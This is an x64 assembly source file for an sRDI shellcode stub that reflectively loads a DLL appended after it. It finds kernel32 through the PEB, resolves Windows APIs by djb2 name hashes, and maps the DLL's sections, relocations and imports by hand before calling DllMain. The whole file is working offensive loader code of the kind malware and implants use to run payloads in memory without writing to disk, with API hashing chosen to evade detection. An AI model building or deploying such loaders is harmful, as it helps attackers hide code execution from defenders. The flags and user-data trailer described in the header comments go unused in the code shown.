; sRDI x64 bootstrap stub
; Reflectively loads a DLL appended after this stub.
; Layout: [STUB][DLL_BYTES][TRAILER]
; Trailer: [flags:4][function_hash:4][user_data_len:4][user_data_off:4]
;
; Assembled with: nasm -f bin -o srdi_stub_x64.bin srdi_stub.asm

bits 64
default rel

section .text

_start:
    ; Prolog — save non-volatile registers
    push rbp
    mov rbp, rsp
    sub rsp, 0x108              ; local variable space (0x108 for 16-byte alignment after 7 pushes)
    push rbx
    push rdi
    push rsi
    push r12
    push r13
    push r14
    push r15

    ; Zero-initialize function pointer slots
    xor eax, eax
    mov [rbp-0x08], rax         ; VirtualAlloc
    mov [rbp-0x10], rax         ; VirtualProtect
    mov [rbp-0x18], rax         ; LoadLibraryA
    mov [rbp-0x20], rax         ; GetProcAddress
    mov [rbp-0x28], rax         ; FlushInstructionCache
    mov [rbp-0x30], rax         ; VirtualFree

    ; Get our own address via call/pop
    call .get_rip
.get_rip:
    pop r12                     ; r12 = address of .get_rip
    sub r12, (.get_rip - _start) ; r12 = _start (base of stub)

    ; Read stub size from the last 4 bytes of the stub
    ; stub_size is patched by the builder at the known offset
    lea rax, [r12 + _stub_size]
    mov r13d, [rax]             ; r13 = stub size (patched)
    lea r14, [r12 + r13]        ; r14 = pointer to DLL bytes

    ; ── Find kernel32.dll via PEB ──────────────────────────────
    mov rax, [gs:0x60]          ; PEB
    mov rax, [rax + 0x18]       ; PEB->Ldr (PEB_LDR_DATA)
    lea rax, [rax + 0x20]       ; &InMemoryOrderModuleList
    mov rbx, [rax]              ; first entry (Flink)

.walk_modules:
    cmp rbx, rax
    je .not_found
    mov rcx, [rbx + 0x50]       ; BaseDllName.Buffer (UNICODE_STRING at offset 0x48, Buffer at +8)
    test rcx, rcx
    jz .next_module
    movzx edx, word [rbx + 0x48] ; BaseDllName.Length
    shr edx, 1                  ; character count

    ; Hash the module name (case-insensitive djb2)
    xor edi, edi                ; hash = 0
    mov edi, 5381
    xor esi, esi
.hash_loop:
    cmp esi, edx
    jge .check_hash
    movzx eax, word [rcx + rsi*2]
    ; to lowercase
    cmp al, 'A'
    jb .no_lower
    cmp al, 'Z'
    ja .no_lower
    or al, 0x20
.no_lower:
    imul edi, edi, 33
    add edi, eax
    inc esi
    jmp .hash_loop

.check_hash:
    cmp edi, 0x7040EE75         ; djb2("kernel32.dll")
    je .found_kernel32
.next_module:
    mov rbx, [rbx]              ; Flink
    jmp .walk_modules

.not_found:
    jmp .exit_fail

.found_kernel32:
    mov r15, [rbx + 0x20]       ; DllBase = InMemoryOrderLinks + 0x20

    ; ── Resolve exports from kernel32 ─────────────────────────
    ; r15 = kernel32 base
    ; We need: VirtualAlloc, VirtualProtect, LoadLibraryA,
    ;          GetProcAddress, FlushInstructionCache, RtlZeroMemory

    ; Parse kernel32's export directory
    mov eax, [r15 + 0x3C]       ; e_lfanew
    lea rdx, [r15 + rax]        ; PE header
    mov eax, [rdx + 0x88]       ; export dir RVA (PE32+ data dir[0])
    test eax, eax
    jz .exit_fail
    lea rbx, [r15 + rax]        ; export directory

    mov ecx, [rbx + 0x18]       ; NumberOfNames
    mov eax, [rbx + 0x20]       ; AddressOfNames RVA
    lea rdi, [r15 + rax]        ; names array
    mov eax, [rbx + 0x24]       ; AddressOfNameOrdinals RVA
    lea rsi, [r15 + rax]        ; ordinals array
    mov eax, [rbx + 0x1C]       ; AddressOfFunctions RVA
    lea r8, [r15 + rax]         ; functions array

    ; Store resolved addresses on stack
    ; [rbp-0x08] = VirtualAlloc
    ; [rbp-0x10] = VirtualProtect
    ; [rbp-0x18] = LoadLibraryA
    ; [rbp-0x20] = GetProcAddress
    ; [rbp-0x28] = FlushInstructionCache
    ; [rbp-0x30] = VirtualFree

    ; Resolve each function by name hash
    xor r9d, r9d               ; index = 0
.resolve_loop:
    cmp r9d, ecx
    jge .resolve_done
    mov eax, [rdi + r9*4]      ; name RVA
    lea rdx, [r15 + rax]       ; name string

    ; Hash the name (djb2)
    push rcx
    push r9
    xor eax, eax
    mov eax, 5381
.name_hash:
    movzx ecx, byte [rdx]
    test cl, cl
    jz .name_done
    imul eax, eax, 33
    add eax, ecx
    inc rdx
    jmp .name_hash
.name_done:

    ; Check against known hashes
    cmp eax, 0x382C0F97         ; djb2("VirtualAlloc")
    jne .not_va
    movzx edx, word [rsi + r9*2]
    mov edx, [r8 + rdx*4]
    lea rdx, [r15 + rdx]
    mov [rbp-0x08], rdx
    jmp .next_resolve
.not_va:
    cmp eax, 0x844FF18D         ; djb2("VirtualProtect")
    jne .not_vp
    movzx edx, word [rsi + r9*2]
    mov edx, [r8 + rdx*4]
    lea rdx, [r15 + rdx]
    mov [rbp-0x10], rdx
    jmp .next_resolve
.not_vp:
    cmp eax, 0x5FBFF0FB         ; djb2("LoadLibraryA")
    jne .not_lla
    movzx edx, word [rsi + r9*2]
    mov edx, [r8 + rdx*4]
    lea rdx, [r15 + rdx]
    mov [rbp-0x18], rdx
    jmp .next_resolve
.not_lla:
    cmp eax, 0xCF31BB1F         ; djb2("GetProcAddress")
    jne .not_gpa
    movzx edx, word [rsi + r9*2]
    mov edx, [r8 + rdx*4]
    lea rdx, [r15 + rdx]
    mov [rbp-0x20], rdx
    jmp .next_resolve
.not_gpa:
    cmp eax, 0xB7DCEDDD         ; djb2("FlushInstructionCache")
    jne .not_fic
    movzx edx, word [rsi + r9*2]
    mov edx, [r8 + rdx*4]
    lea rdx, [r15 + rdx]
    mov [rbp-0x28], rdx
    jmp .next_resolve
.not_fic:
    cmp eax, 0x668FCF2E         ; djb2("VirtualFree")
    jne .next_resolve
    movzx edx, word [rsi + r9*2]
    mov edx, [r8 + rdx*4]
    lea rdx, [r15 + rdx]
    mov [rbp-0x30], rdx

.next_resolve:
    pop r9
    pop rcx
    inc r9d
    jmp .resolve_loop

.resolve_done:
    ; Verify we resolved all functions
    cmp qword [rbp-0x08], 0
    je .exit_fail
    cmp qword [rbp-0x20], 0
    je .exit_fail

    ; ── Map the DLL ───────────────────────────────────────────
    ; r14 = DLL bytes in memory

    ; Parse the DLL's PE header
    mov eax, [r14 + 0x3C]       ; e_lfanew
    lea rbx, [r14 + rax]        ; PE header
    add rbx, 4                   ; COFF header

    movzx ecx, word [rbx + 16]  ; SizeOfOptionalHeader
    lea r9, [rbx + 20]          ; optional header

    ; Get image base, size of image, entry point
    mov rax, [r9 + 24]          ; ImageBase (PE32+)
    mov [rbp-0x38], rax          ; save preferred base
    mov eax, [r9 + 56]          ; SizeOfImage
    mov [rbp-0x40], eax          ; save SizeOfImage
    mov eax, [r9 + 16]          ; AddressOfEntryPoint
    mov [rbp-0x48], eax          ; save entry point RVA
    mov eax, [r9 + 60]          ; SizeOfHeaders
    mov [rbp-0x50], eax          ; save SizeOfHeaders

    ; VirtualAlloc(NULL, SizeOfImage, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)
    sub rsp, 0x20
    xor ecx, ecx                ; lpAddress = NULL
    mov edx, [rbp-0x40]         ; dwSize = SizeOfImage
    mov r8d, 0x3000              ; MEM_COMMIT | MEM_RESERVE
    mov r9d, 0x04                ; PAGE_READWRITE
    call qword [rbp-0x08]        ; VirtualAlloc
    add rsp, 0x20
    test rax, rax
    jz .exit_fail
    mov [rbp-0x58], rax          ; save allocated base

    ; Copy PE headers
    mov rdi, rax                 ; dest = allocated base
    mov rsi, r14                 ; src = DLL bytes
    mov ecx, [rbp-0x50]         ; count = SizeOfHeaders
    rep movsb

    ; ── Map sections ──────────────────────────────────────────
    mov eax, [r14 + 0x3C]       ; e_lfanew
    lea rbx, [r14 + rax + 4]    ; COFF header
    movzx r8d, word [rbx + 2]   ; NumberOfSections
    movzx ecx, word [rbx + 16]  ; SizeOfOptionalHeader
    lea rbx, [rbx + 20 + rcx]   ; first section header

    xor r9d, r9d                ; section index
.map_section:
    cmp r9d, r8d
    jge .sections_done

    mov eax, [rbx + 16]         ; SizeOfRawData
    test eax, eax
    jz .skip_section

    mov esi, [rbx + 20]         ; PointerToRawData
    lea rsi, [r14 + rsi]        ; src = DLL + PointerToRawData

    mov edi, [rbx + 12]         ; VirtualAddress
    mov rax, [rbp-0x58]
    lea rdi, [rax + rdi]        ; dest = base + VirtualAddress

    mov ecx, [rbx + 16]         ; SizeOfRawData
    rep movsb

.skip_section:
    add rbx, 40                 ; next section header
    inc r9d
    jmp .map_section

.sections_done:
    ; ── Process relocations ───────────────────────────────────
    mov rax, [rbp-0x58]          ; actual base
    mov rcx, [rbp-0x38]          ; preferred base
    sub rax, rcx
    mov [rbp-0x60], rax          ; delta
    test rax, rax
    jz .reloc_done               ; no relocation needed if loaded at preferred base

    ; Find relocation directory (data dir index 5)
    mov eax, [r14 + 0x3C]
    lea rbx, [r14 + rax + 4 + 20] ; optional header
    mov eax, [rbx + 112 + 5*8]    ; reloc dir RVA (PE32+, data dir[5])
    test eax, eax
    jz .reloc_done
    mov ecx, [rbx + 112 + 5*8 + 4] ; reloc dir size
    test ecx, ecx
    jz .reloc_done

    mov rdi, [rbp-0x58]
    lea rsi, [rdi + rax]         ; reloc block pointer
    lea rdx, [rsi + rcx]        ; end of reloc data

.reloc_block:
    cmp rsi, rdx
    jge .reloc_done
    mov eax, [rsi]               ; VirtualAddress of block
    mov ecx, [rsi + 4]           ; SizeOfBlock
    test ecx, ecx
    jz .reloc_done
    cmp ecx, 8
    jle .reloc_next_block

    lea r8, [rsi + 8]           ; first entry
    sub ecx, 8
    shr ecx, 1                   ; number of entries

.reloc_entry:
    test ecx, ecx
    jz .reloc_next_block
    movzx r9d, word [r8]
    mov r10d, r9d
    shr r10d, 12                ; type
    and r9d, 0x0FFF             ; offset

    cmp r10d, 10                ; IMAGE_REL_BASED_DIR64
    jne .reloc_skip
    mov r11d, [rsi]             ; block VirtualAddress
    add r11d, r9d
    add r11, rdi                ; absolute address in mapped image
    mov rax, [r11]
    add rax, [rbp-0x60]         ; apply delta
    mov [r11], rax

.reloc_skip:
    add r8, 2
    dec ecx
    jmp .reloc_entry

.reloc_next_block:
    mov ecx, [rsi + 4]          ; SizeOfBlock
    add rsi, rcx
    jmp .reloc_block

.reloc_done:
    ; ── Resolve imports ───────────────────────────────────────
    mov eax, [r14 + 0x3C]
    lea rbx, [r14 + rax + 4 + 20] ; optional header
    mov eax, [rbx + 112 + 1*8]    ; import dir RVA (data dir[1])
    test eax, eax
    jz .imports_done

    mov rdi, [rbp-0x58]
    lea rsi, [rdi + rax]         ; import descriptor array

.import_dll:
    mov eax, [rsi + 12]         ; Name RVA
    test eax, eax
    jz .imports_done

    ; LoadLibraryA(name)
    lea rcx, [rdi + rax]        ; dll name string
    sub rsp, 0x20
    call qword [rbp-0x18]       ; LoadLibraryA
    add rsp, 0x20
    test rax, rax
    jz .import_next
    mov r10, rax                ; r10 = loaded DLL base

    ; Walk the IAT
    mov eax, [rsi]              ; OriginalFirstThunk RVA (or 0)
    test eax, eax
    jnz .have_oft
    mov eax, [rsi + 16]        ; FirstThunk as fallback
.have_oft:
    lea r8, [rdi + rax]        ; ILT/INT pointer
    mov eax, [rsi + 16]        ; FirstThunk RVA
    lea r9, [rdi + rax]        ; IAT pointer

.import_entry:
    mov rax, [r8]              ; thunk value
    test rax, rax
    jz .import_next

    ; Check if import by ordinal (bit 63 set)
    bt rax, 63
    jc .import_ordinal

    ; Import by name
    lea rcx, [rdi + rax + 2]   ; skip Hint, point to Name
    mov rdx, rcx               ; function name
    mov rcx, r10               ; module handle
    sub rsp, 0x20
    call qword [rbp-0x20]      ; GetProcAddress
    add rsp, 0x20
    jmp .store_import

.import_ordinal:
    and eax, 0xFFFF            ; ordinal number
    mov edx, eax
    mov rcx, r10
    sub rsp, 0x20
    call qword [rbp-0x20]      ; GetProcAddress(hModule, ordinal)
    add rsp, 0x20

.store_import:
    mov [r9], rax              ; write to IAT
    add r8, 8                  ; next ILT entry
    add r9, 8                  ; next IAT entry
    jmp .import_entry

.import_next:
    add rsi, 20                ; next import descriptor (sizeof = 20)
    jmp .import_dll

.imports_done:
    ; ── Set section permissions ───────────────────────────────
    mov eax, [r14 + 0x3C]
    lea rbx, [r14 + rax + 4]    ; COFF header
    movzx r8d, word [rbx + 2]   ; NumberOfSections
    movzx ecx, word [rbx + 16]  ; SizeOfOptionalHeader
    lea rbx, [rbx + 20 + rcx]   ; first section header

    xor r9d, r9d
.protect_section:
    cmp r9d, r8d
    jge .protect_done

    mov eax, [rbx + 8]          ; VirtualSize
    test eax, eax
    jz .skip_protect

    ; Determine protection from Characteristics
    mov ecx, [rbx + 36]         ; Characteristics
    xor edx, edx                ; protection = 0

    ; IMAGE_SCN_MEM_EXECUTE = 0x20000000
    ; IMAGE_SCN_MEM_READ    = 0x40000000
    ; IMAGE_SCN_MEM_WRITE   = 0x80000000
    test ecx, 0x20000000
    jz .no_exec
    test ecx, 0x80000000
    jz .exec_ro
    mov edx, 0x40               ; PAGE_EXECUTE_READWRITE
    jmp .do_protect
.exec_ro:
    mov edx, 0x20               ; PAGE_EXECUTE_READ
    jmp .do_protect
.no_exec:
    test ecx, 0x80000000
    jz .readonly
    mov edx, 0x04               ; PAGE_READWRITE
    jmp .do_protect
.readonly:
    mov edx, 0x02               ; PAGE_READONLY

.do_protect:
    push r8
    push r9
    push rbx

    mov edi, [rbx + 12]         ; VirtualAddress
    mov rax, [rbp-0x58]
    lea rcx, [rax + rdi]        ; lpAddress
    mov r8d, edx                ; flNewProtect
    mov edx, [rbx + 8]          ; VirtualSize (dwSize)
    lea r9, [rbp-0x68]          ; lpflOldProtect
    sub rsp, 0x20
    call qword [rbp-0x10]       ; VirtualProtect
    add rsp, 0x20

    pop rbx
    pop r9
    pop r8

.skip_protect:
    add rbx, 40
    inc r9d
    jmp .protect_section

.protect_done:
    ; ── Flush instruction cache ───────────────────────────────
    mov rcx, -1                  ; GetCurrentProcess()
    mov rdx, [rbp-0x58]         ; base
    mov r8d, [rbp-0x40]         ; SizeOfImage
    sub rsp, 0x20
    call qword [rbp-0x28]       ; FlushInstructionCache
    add rsp, 0x20

    ; ── Call DllMain(hInstance, DLL_PROCESS_ATTACH, NULL) ─────
    mov rcx, [rbp-0x58]         ; hinstDLL = base
    mov edx, 1                  ; fdwReason = DLL_PROCESS_ATTACH
    xor r8d, r8d                ; lpvReserved = NULL
    mov eax, [rbp-0x48]         ; entry point RVA
    add rax, [rbp-0x58]         ; entry point absolute
    sub rsp, 0x20
    call rax                    ; DllMain
    add rsp, 0x20

    ; ── Return mapped base ────────────────────────────────────
    mov rax, [rbp-0x58]
    jmp .exit

.exit_fail:
    xor eax, eax

.exit:
    pop r15
    pop r14
    pop r13
    pop r12
    pop rsi
    pop rdi
    pop rbx
    leave
    ret

; Stub size marker — patched by the builder
_stub_size:
    dd 0xDEADBEEF               ; replaced with actual stub size
